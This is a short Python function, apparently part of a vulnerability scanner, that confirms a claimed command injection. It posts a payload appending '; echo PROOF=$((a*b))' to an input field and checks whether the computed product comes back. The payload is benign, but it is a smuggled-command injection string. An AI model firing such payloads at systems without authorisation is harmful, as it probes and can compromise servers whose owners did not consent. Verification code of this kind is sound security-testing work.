import secrets

from tools.tools import _session


def verify_command_injection(finding: dict, extra_fields: dict = None) -> dict:
    """Independently re-test a claimed command injection using a COMPUTED proof.

    Injects an arithmetic command whose result does not appear in the input, so a
    match proves the server executed it (not merely reflected our payload back).
    """
    url = finding["url"]
    parameter = finding["parameter"]

    # Two random operands; their product is the proof-of-execution token.
    a = secrets.randbelow(90000) + 10000
    b = secrets.randbelow(90000) + 10000
    expected = str(a * b)  # not present anywhere in the payload we send

    payload = f"127.0.0.1; echo PROOF=$(({a}*{b}))"
    data = {parameter: payload}
    if extra_fields:
        data.update(extra_fields)

    try:
        resp = _session.post(url, data=data, timeout=30)
    except Exception as e:
        return {"verified": False, "expected": expected, "error": str(e)}

    verified = expected in resp.text
    return {
        "verified": verified,
        "expected": expected,
        "payload": payload,
        "status": resp.status_code,
    }